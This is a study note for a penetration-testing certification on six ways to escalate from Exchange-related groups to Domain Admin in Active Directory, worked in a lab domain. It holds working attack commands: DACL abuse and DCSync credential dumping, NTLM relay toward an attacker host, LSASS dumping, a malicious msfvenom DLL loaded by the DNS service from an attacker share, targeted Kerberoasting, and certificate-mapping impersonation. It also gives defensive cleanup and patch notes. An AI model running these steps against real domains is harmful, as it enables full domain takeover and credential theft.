---
titulo: "Exchange in AD: identification and exploitation"
tipo: técnica
certificacion: CPTS
area: Active Directory
fase: Privilege escalation
fecha: 2026-12-04
actualizado: 2026-12-09
resumen: "How Exchange is granted very broad permissions in AD when it is installed. Six techniques that allow privilege escalation to Domain Admin, and where they stand after the patches: why they work, how to identify them, manual exploitation, cleanup and patches."
tags: [Active Directory, Kerberos, Privilege escalation, DCSync, Exchange]
---

In **Active Directory**, when we talk about **Exchange** (usually **Microsoft Exchange Server** or its cloud version, **Exchange Online**) we mean *Microsoft*'s email, calendar and collaboration platform, which relies directly on Active Directory to work.

**Exchange** is granted very broad permissions in AD when it is installed, which gives an attacker several paths to **Domain Admin** depending on the preconditions. The table below lists each technique, what it requires, what exploiting it gets you and where it stands after the patch.

| Technique | What you need | What you get | Status after the patch |
| --- | --- | --- | --- |
| 1. EWP: WriteDacl on the domain | Being a member of `Exchange Windows Permissions` (or being able to add yourself) | Replication rights → DCSync → full compromise | Mitigated by the Feb 2019 CUs (Inherit-Only flag). EWP is still a target against unprotected users |
| 2. Organization Management | Being a member of `Organization Management` | Full control of the OU → you add yourself to EWP (technique 1); plus access to every mailbox | Control of the OU is by design; it isn't "patched" |
| 3. Compromised Exchange server | SYSTEM on an Exchange server (ProxyShell, ProxyLogon…) | Its computer account is already in EWP + credentials in LSASS | By design. PrivExchange (relay) mitigated in 2019 |
| 4. DACL on DnsAdmins | Being a member of EWP or `Exchange Trusted Subsystem` | You add yourself to `DnsAdmins` → you load a DLL on the DC as SYSTEM | Mitigated by the Jun 2019 CUs |
| 5. Public-Information → SPN | Being a member of `Exchange Enterprise Servers` or ETS | You write an SPN to a privileged account → targeted Kerberoasting | Mitigated by the Jun 2019 CUs |
| 6. Public-Information → altSecurityIdentities | Being a member of `Exchange Enterprise Servers` or ETS | You map a certificate to a privileged user → you log on as them | Mitigated by the Jun 2019 CUs; also KB5014754 (enforcement in 2025) |

## Base recon

Before exploiting anything, we need to find out whether **Exchange** is there, which version it is, who is in the sensitive groups and who has abusable permissions over them.

### Locating the Exchange servers

A single query is enough to locate the Exchange servers, since the **Exchange** **SCP** lives in the **Configuration partition**:

```bash
ldapsearch -x -H ldap://$DC_IP -D "$USR@$DOMAIN" -w $PASS \
  -b "CN=Configuration,$DOMAIN_DN" "(objectClass=msExchExchangeServer)" \
  cn serialNumber networkAddress
```

![Identifying the Exchange server and its version](../images/exchange4.png)

`serialNumber` gives you the exact version and CU level. With that we know whether the environment has the February 2019 and June 2019 CUs, that is, which techniques we can use.

### Exchange groups and their members

From Linux we can list the **Exchange** groups and their members:

```bash
nxc ldap $DC_IP -u $USR -p $PASS --groups | grep -i exchange
nxc ldap $DC_IP -u $USR -p $PASS --query "(memberOf=CN=Exchange Windows Permissions,OU=Microsoft Exchange Security Groups,$DOMAIN_DN)" ""
```

![Identifying the Exchange groups](../images/exchange5.png)

From Windows:

```powershell
# ActiveDirectory
Get-ADGroupMember -Identity "Exchange Windows Permissions" -Recursive
Get-ADGroupMember -Identity "Organization Management" -Recursive
# PowerView
Get-DomainGroupMember -Identity "Exchange Trusted Subsystem" -Recurse   
```
Look for regular user accounts, computer accounts that don't belong to Exchange, and nested groups.

### Key ACLs and BloodHound

**BloodHound** is the fastest way to see whether the **Exchange** groups have dangerous edges and whether anyone can reach them.

We can use the following *Cypher* queries:

- What does EWP have over the domain object? Ideally, we want to find DCSync, WriteDacl or GenericAll

```cypher
MATCH p=(g:Group)-[r]->(d:Domain) WHERE g.name STARTS WITH 'EXCHANGE WINDOWS PERMISSIONS' RETURN p
```

![EWP with WriteDacl over the domain](../images/exchange1.png)

- Who can add members to EWP or write its DACL?

```cypher
MATCH p=(n)-[r:AddMember|GenericAll|GenericWrite|WriteDacl|WriteOwner|Owns]->(g:Group) WHERE g.name STARTS WITH 'EXCHANGE WINDOWS PERMISSIONS' RETURN p
```

![Objects allowed to add members to EWP or write its DACL](../images/exchange2.png)

- Path from the users we control to any Exchange group

```cypher
MATCH p=shortestPath((u:User {owned:true})-[*1..]->(g:Group)) WHERE g.name CONTAINS 'EXCHANGE' RETURN p
```

## Technique 1: EWP -> WriteDacl on the domain -> DCSync

When Exchange 2010/2013/2016 is prepared with `setup /PrepareAD`, two ACEs are placed on the domain object for `Exchange Windows Permissions`, and both are missing the `INHERIT_ONLY_ACE` flag. As a result, WriteDacl isn't limited to the child users but also applies to the domain root itself. In other words, any member of EWP can rewrite the domain's DACL and grant themselves replication rights (DCSync).

### Identification

We can manually check whether EWP still has WriteDacl over the domain root with the following command:

```powershell
$ewp = (Get-ADGroup "Exchange Windows Permissions").SID
(Get-Acl "AD:$DOMAIN_DN").Access | Where-Object { $_.IdentityReference -match 'Exchange Windows Permissions' -and $_.ActiveDirectoryRights -match 'WriteDacl' } |
  Format-List IdentityReference,ActiveDirectoryRights,ObjectType,InheritanceType,InheritanceFlags
```

It is vulnerable if `WriteDacl` shows up and `InheritanceType` is `None` or `All`, that is, not restricted to descendants.

![Identifying technique 1 from Windows](../images/exchange6.png)

Or in **BloodHound**, if there is a `WriteDacl` (or `DCSync`/`GenericAll`) edge from `EXCHANGE WINDOWS PERMISSIONS` to the domain node:

![Technique 1 confirmed: Exchange Windows Permissions has WriteDacl over the domain](../images/exchange3.png)

### Exploitation

We start from a user called `Pepe Botella` who belongs to the **Account Operators** group.

1. Add yourself to the **EWP** group. For this you need `AddMember`/`GenericAll` permissions, for example via **Account Operators**.

![Account Operators has GenericAll over EWP](../images/exchange7.png)

We get the **DN** (**Distinguished Name**) of the **Exchange Windows Permissions** group.

```bash
bloodyAD --host ACADEMY-EA-DC01 -d inlanefreight.local -u 'Pepe Botella' -p 'password1234!' get object 'Exchange Windows Permissions' --attr distinguishedName
```

![Getting the DN to use it later](../images/exchange8.png)

We add the user `Pepe Botella` to the **EWP** group

```bash
bloodyAD --host ACADEMY-EA-DC01 -d inlanefreight.local -u 'Pepe Botella' -p 'password1234!' add groupMember 'CN=Exchange Windows Permissions,OU=Microsoft Exchange Security Groups,DC=INLANEFREIGHT,DC=LOCAL' 'CN=Pepe Botella,CN=Users,DC=INLANEFREIGHT,DC=LOCAL'
```

![Adding the user Pepe Botella to the EWP group](../images/exchange9.png)

2. Use the group's `WriteDacl` to give the user `Pepe Botella` DCSync over the domain object.

```bash
impacket-dacledit -action write -rights DCSync -principal 'Pepe Botella' -target-dn 'DC=INLANEFREIGHT,DC=LOCAL' inlanefreight.local/'Pepe Botella':'password1234!' -dc-ip 172.16.5.5
```

![DCSync successfully granted to the user Pepe Botella](../images/exchange10.png)

3. Run DCSync

```bash
impacket-secretsdump -just-dc-user INLANEFREIGHT/Administrator inlanefreight.local/'Pepe Botella':'password1234!'@172.16.5.5
```

![Successful DCSync returning the domain Administrator's keys and NTLM hash](../images/exchange11.png)

### Cleanup

1. Remove the DCSync ACE we granted ourselves

```bash
impacket-dacledit -action remove -rights DCSync -principal 'Pepe Botella' -target-dn 'DC=INLANEFREIGHT,DC=LOCAL' inlanefreight.local/'Pepe Botella':'password1234!' -dc-ip 172.16.5.5
```
![Revoking DCSync from the user Pepe Botella](../images/exchange12.png)

2. Remove the user from the **EWP** group

```bash
bloodyAD --host 172.16.5.5 -d inlanefreight.local -u 'Pepe Botella' -p 'password1234!' remove groupMember 'Exchange Windows Permissions' 'Pepe Botella'
```
![User Pepe Botella successfully removed from the EWP group](../images/exchange13.png)

### Patch notes

Microsoft marked that ACE as "Inherit Only" in the February 2019 CUs; for it to take effect, `/PrepareAD` has to be run again with the new CU. Even when patched, EWP keeps WriteDacl over the users not protected by AdminSDHolder, so it is still a very interesting group.

## Technique 2: Organization Management -> control of the OU -> EWP

**Organization Management** is the highest-ranking **Exchange** group, the **Domain Admins** of email so to speak. Its escalation comes from having full control over the **Microsoft Exchange Security Groups** OU, where **EWP** lives. That lets it change the members of **EWP** and chain into technique 1. It also has access to any mailbox.

### Identification

In **BloodHound**, check whether there is a `GenericAll`/`Owns` edge from `ORGANIZATION MANAGEMENT` to the OU or directly to `EXCHANGE WINDOWS PERMISSIONS`.

![Organization Management group with GenericAll over the OU](../images/exchange14.png)

The following command also shows whether there is full control over the OU that contains the **Exchange** groups:

```powershell
$domainDN = (Get-ADDomain).DistinguishedName
$ou = "OU=Microsoft Exchange Security Groups,$domainDN"
(Get-Acl "AD:$ou").Access | Where-Object { $_.IdentityReference -match 'Organization Management' } | Format-List IdentityReference,ActiveDirectoryRights,AccessControlType
```

![Permissions confirming full control over the OU](../images/exchange15.png)

### Exploitation

We start from the user `Pepe Botella`, who belongs to the **Account Operators** group, which has `GenericAll` over the **Organization Management** group.

1. Add the user `Pepe Botella` to the **Organization Management** group

```bash
bloodyAD --host ACADEMY-EA-DC01 -d inlanefreight.local -u 'Pepe Botella' -p 'password1234!' add groupMember 'CN=Organization Management,OU=Microsoft Exchange Security Groups,DC=INLANEFREIGHT,DC=LOCAL' 'CN=Pepe Botella,CN=Users,DC=INLANEFREIGHT,DC=LOCAL'
```

![User successfully added to the Organization Management group](../images/exchange16.png)

2. Add the account to the **Exchange Windows Permissions** group and carry on with the exploitation from technique 1.

```bash
bloodyAD --host ACADEMY-EA-DC01 -d inlanefreight.local -u 'Pepe Botella' -p 'password1234!' add groupMember 'CN=Exchange Windows Permissions,OU=Microsoft Exchange Security Groups,DC=INLANEFREIGHT,DC=LOCAL' 'CN=Pepe Botella,CN=Users,DC=INLANEFREIGHT,DC=LOCAL'
```

![User successfully added to the EWP group](../images/exchange17.png)

From here we would continue with technique 1.

#### Related exploitation - Mailbox access

Another implication of belonging to the **Organization Management** group is the ability to read mailboxes.

From the **Exchange Management Shell**:

```powershell
Add-MailboxPermission -Identity "ceo@example.com" -User $USR -AccessRights FullAccess -InheritanceType All
```

Then you open it via OWA or export it with New-MailboxExportRequest

If you don't have the shell but do have credentials for someone with these rights, *MailSniper* (`Invoke-GlobalMailSearch`, `Get-GlobalAddressList`) does the same from the outside against OWA/EWS.

### Cleanup

```powershell
Remove-MailboxPermission -Identity "ceo@example.com" -User $USR -AccessRights FullAccess -Confirm:$false
```

And, if you took the route to DA, undo the EWP membership and the DCSync ACE as in technique 1.

### Patch notes

Control of the OU is intentional (Exchange needs to manage its own groups), so there is no "patch". The mitigation is the split permissions model (AD split) and not putting system administrators in Organization Management for convenience.

## Technique 3: Compromised Exchange server

An **Exchange** server usually escalates straight to **Domain Admin** for two reasons:

### Reason 1 - The computer account is already in EWP

If you are SYSTEM on the server, you act on the network as its computer account (`EXCH01$`), which sits under `Exchange Trusted Subsystem` and, through it, under **EWP**. In other words, you directly have the **WriteDacl** from technique 1 without touching any group. From SYSTEM, you launch **DCSync** authenticated as the computer account:

```bash
impacket-secretsdump -just-dc-user krbtgt "$DOMAIN/EXCH01\$@$DC_IP" -hashes :<nthash>
```

#### PrivExchange (CVE-2019-0686 and CVE-2019-0724)

This vulnerability exploited exactly that without setting foot on the server: it forced **Exchange** to authenticate to your machine by abusing the EWS push API (`pushSubscribe`), and relayed that NTLM authentication to a DC over LDAP, impersonating `EXCH$` to use its **WriteDacl** and give you **DCSync**.

```bash
impacket-ntlmrelayx -t ldap://$DC_IP --escalate-user $USR
```

```bash
python privexchange.py -ah $ATTACKER_IP $EXCH -u $USR -p $PASS -d $DOMAIN
```

It has been mitigated since the February 2019 CUs: Exchange no longer authenticates with its computer account in push notifications and loses that WriteDacl (`/PrepareAD` has to be run again). On top of that, LDAP signing and channel binding stop the relay. Even so, it can still be found in legacy environments.

### Reason 2 - Credentials in memory

OWA/EWS/ActiveSync with basic or form-based auth receive the user's password in clear text and use it to log on to AD on their behalf. That logon leaves the credentials in *LSASS*. With *SYSTEM* on the server:

- With mimikatz:

```text
privilege::debug
sekurlsa::logonpasswords
``` 

- Dumping LSASS and processing it offline with pypykatz:

```bash
pypykatz lsa minidump lsass.dmp
```

With many users logging in through OWA, plus administrators connecting to the server over RDP, you are very likely to get NT hashes (and clear-text passwords if WDigest is enabled).

### Getting SYSTEM on the Exchange server

To exploit this technique, getting *SYSTEM* on the **Exchange** server is a must. It isn't common, but Exchange itself has vulnerabilities that, if left unpatched, allow RCE as SYSTEM: **ProxyLogon** (CVE-2021-26855 + 27065) and **ProxyShell** (CVE-2021-34473 / 34523 / 31207).

### Cleanup

Delete any webshells or artifacts left by ProxyLogon/ProxyShell, any LSASS dump you uploaded and the EWS subscriptions you created. Document the accounts whose credentials were exposed so the client can rotate them.

## Technique 4: DACL on DnsAdmins

The DnsAdmins group has three ACEs inherited from the domain object: **EWP** can write its `member` and `managedBy` attributes, and `Exchange Trusted Subsystem` has `WriteDacl` over the group. This lets a member of **EWP** add themselves to **DnsAdmins**, and a member of **ETS** grant themselves the permission to do the same afterwards. On top of that, **DnsAdmins** allows, by design, loading an arbitrary DLL into the DC's DNS service, which runs as *SYSTEM*.

The exploitation chain would go from an **Exchange** group to execution as *SYSTEM* on the DC.

### Identification

Enumerate the **DACL** of the **DnsAdmins** group looking for the **EWP**/**ETS** ACEs.

In BloodHound you see it as AddMember / WriteDacl / GenericWrite edges from **EXCHANGE WINDOWS PERMISSIONS** or **EXCHANGE TRUSTED SUBSYSTEM** to the **DNSADMINS** node. And for the final jump, **DnsAdmins** flagged as a group able to load a DLL on the DC.

### Exploitation

1. If needed, add yourself to **EWP** following the steps in technique 1.

2. Add yourself to the **DnsAdmins** group using **EWP**'s WriteProp 'member'

```bash
bloodyAD -u $USR -p $PASS -d $DOMAIN --host $DC_IP add groupMember "DnsAdmins" "$USR"
```

3. Log on again to refresh the token

With the user now in **DnsAdmins**, the DC's DNS service is told to load a DLL (the UNC path points to our share) and the service is restarted:

4. Generate a malicious DLL, for example with msfvenom

```bash
msfvenom -p windows/x64/exec CMD='net group "Domain Admins" '$USR' /add /domain' -f dll -o evil.dll
```

5. Register the DLL as a DNS server-level plugin

```powershell
dnscmd $DC_HOST /config /serverlevelplugindll \\$ATTACKER_IP\share\evil.dll
```

6. Restart the DNS service so it loads the DLL, if we have permission to do so; otherwise, wait for the service to be restarted.


```powershell
sc.exe \\$DC_HOST stop dns
sc.exe \\$DC_HOST start dns
```

On startup, `dns.exe` (SYSTEM on the DC) loads the DLL and runs the payload, compromising the DC.

### Cleanup

To clean up, the plugin key has to be removed.

```powershell
dnscmd $DC_HOST /config /serverlevelplugindll ""
```

Restart the DNS service again

```powershell
sc.exe \\$DC_HOST stop dns ; sc.exe \\$DC_HOST start dns
```

And remove the user from the **DnsAdmins** group

```powershell
Remove-ADGroupMember -Identity DnsAdmins -Members $USR -Confirm:$false
```

### Patch notes

Mitigated in the June 2019 CUs (running /PrepareAD again denies or removes those ACEs).

## Technique 5: Public-Information -> SPN -> Kerberoasting

`Exchange Enterprise Servers` (EES) and `Exchange Trusted Subsystem` (ETS) have `WriteProperty` over the **Public-Information** property set, which includes the `servicePrincipalName` attribute. The ACEs are on both the domain object and **AdminSDHolder**, so it reaches even the protected privileged accounts.

### Identification

On Kali with impacket dacledit:

- ETS ACEs on the domain object

```bash
impacket-dacledit -action read -principal "Exchange Trusted Subsystem" -target-dn "$DOMAIN_DN" "$DOMAIN/$USR:$PASS" -dc-ip $DC_IP
```

- ETS ACEs on AdminSDHolder

```bash
impacket-dacledit -action read -principal "Exchange Trusted Subsystem" -target-dn "CN=AdminSDHolder,CN=System,$DOMAIN_DN" "$DOMAIN/$USR:$PASS" -dc-ip $DC_IP
```

In the output, look for an `ACCESS_ALLOWED_OBJECT` ACE with **WriteProperty** and **Object type**: `e48d0154-...(Public-Information)`. If -principal can't resolve the name, use the group's SID, which you can get with `nxc ldap ... --groups`.

In (recent) BloodHound CE, look for a WriteSPN edge from **EXCHANGE TRUSTED SUBSYSTEM** / **EXCHANGE ENTERPRISE SERVERS** to domain accounts: it is exactly this capability (writing the SPN → targeted Kerberoasting).

### Exploitation

1. Add an *SPN* to the target account. For this you need the **EES**/**ETS** WriteProp

```bash
bloodyAD -u $USR -p $PASS -d $DOMAIN --host $DC_IP set object "CN=TargetAdmin,..." servicePrincipalName -v "fake/roast1"
```

Careful: `set object` replaces any SPNs the account already had. If it had any, write them down first and pass them too (one `-v` per value) so you don't break its services.

2. Request the TGS and dump it

```bash
impacket-GetUserSPNs "$DOMAIN/$USR:$PASS" -dc-ip $DC_IP -request-user TargetAdmin -outputfile tgs.hash
```

3. Crack it offline

```bash
hashcat -m 13100 tgs.hash rockyou.txt
```

If possible, force RC4 (etype 23), since those tickets crack much faster than AES ones.

### Cleanup

Delete the *SPNs* we added. Without `-v`, bloodyAD clears the attribute; if the account had SPNs of its own, put them back with `-v`.

```bash
bloodyAD -u $USR -p $PASS -d $DOMAIN --host $DC_IP set object "CN=TargetAdmin,..." servicePrincipalName
```

### Patch notes

It was mitigated in the June 2019 CUs (/PrepareAD denies/removes the ACEs). The underlying defense is long, random passwords on sensitive accounts: that way, even if someone writes the *SPN*, a strong password won't be cracked.

## Technique 6: Public-Information -> altSecurityIdentities

Similar to technique 5: **EES** and **ETS** have `WriteProperty` over the Public-Information property set, which besides the SPN includes `altSecurityIdentities`. This attribute maps a certificate to an account. If you can write it on a privileged account, you associate it with a certificate you control and log on as that account via PKINIT.

For this, the domain must use smart card logon or have CAs in the NTAuth container (PKINIT). You also need to control a certificate, with its private key, issued by a CA trusted by the forest. Finally, you need to be a member of **ETS** or **EES**.

### Identification

1. Confirm write access to `altSecurityIdentities`, as in technique 5.

- ETS ACEs on the domain object

```bash
impacket-dacledit -action read -principal "Exchange Trusted Subsystem" -target-dn "$DOMAIN_DN" "$DOMAIN/$USR:$PASS" -dc-ip $DC_IP
```

- ETS ACEs on AdminSDHolder

```bash
impacket-dacledit -action read -principal "Exchange Trusted Subsystem" -target-dn "CN=AdminSDHolder,CN=System,$DOMAIN_DN" "$DOMAIN/$USR:$PASS" -dc-ip $DC_IP
```

2. Check that the PKI is operational (CA in NTAuth + a template you can enroll in).

```bash
certipy find -u "$USR@$DOMAIN" -p "$PASS" -dc-ip $DC_IP -stdout
```

In the output, look for an enterprise CA whose certificate is in the NTAuth store (that is what enables PKINIT), and at least one template you can enroll in that allows Client Authentication (the default User template works). Add -vulnerable to highlight abusable templates.

3. Is anything already mapped on sensitive accounts? (and can EES/ETS write to it?)

- On Linux:

```bash
ldapsearch -x -H ldap://$DC_IP -D "$USR@$DOMAIN" -w "$PASS" -b "$DOMAIN_DN" "(samaccountname=da-admin)" altSecurityIdentities
```

- On Windows:

```powershell
Get-ADUser da-admin -Properties altSecurityIdentities | Select-Object -Expand altSecurityIdentities
```

### Exploitation

The mapping formats (from weakest to strongest, which matters because of KB5014754) look like this:

```
X509:<I>DC=local,DC=lab,CN=LAB-CA<S>CN=testuser   ← issuer + subject (weak)
X509:<SKI>b2a4...                                  ← Subject Key Identifier
X509:<SHA1-PUKEY>9f3b...                           ← public key hash (strong)
X509:<I>...<SR>0a1b...                             ← issuer + reversed serial number (strong)
```

1. Write the mapping with the **EES**/**ETS** **WriteProp**. With KB5014754 enforcement, a weak mapping (issuer + subject) no longer authenticates, so a strong one is used: issuer + serial number of your certificate, with the bytes reversed.

```bash
# Serial number of attacker.crt (the certificate in attacker.pfx) with the bytes reversed
SERIAL=$(openssl x509 -in attacker.crt -noout -serial | cut -d= -f2 | fold -w2 | tac | tr -d '\n')
bloodyAD -u $USR -p $PASS -d $DOMAIN --host $DC_IP set object "CN=Administrator,CN=Users,$DOMAIN_DN" altSecurityIdentities -v "X509:<I>DC=local,DC=lab,CN=LAB-CA<SR>$SERIAL"
```

As with SPNs, `set object` replaces any mappings that were already there.

2. Authenticate as the target account with your cert (PKINIT → TGT) and get its hash

```bash
certipy auth -pfx attacker.pfx -username administrator -domain $DOMAIN -dc-ip $DC_IP
```

### Cleanup

Delete the mapping you added (without `-v`, bloodyAD clears the attribute; if there were legitimate mappings, put them back with `-v`)

```bash
bloodyAD -u $USR -p $PASS -d $DOMAIN --host $DC_IP set object "CN=Administrator,CN=Users,$DOMAIN_DN" altSecurityIdentities
```

And undo the ETS/EES membership if you added yourself.

### Patch notes

It has no patch of its own: the defense is to deploy Exchange in Split Permissions mode. That said, since it relies on the same Public-Information ACEs as technique 5, the June 2019 /PrepareAD that denies those ACEs also cuts it off.

KB5014754 ("strong" mappings) makes it harder but doesn't eliminate it: with enforcement, mandatory since September 2025, weak mappings (issuer + subject, subject only or email) no longer work for authentication, but a strong one for a certificate of yours (issuer + serial number, SKI or public key hash) does. SpecterOps documents this abuse as ESC14. Check which mode the DCs are in (StrongCertificateBindingEnforcement).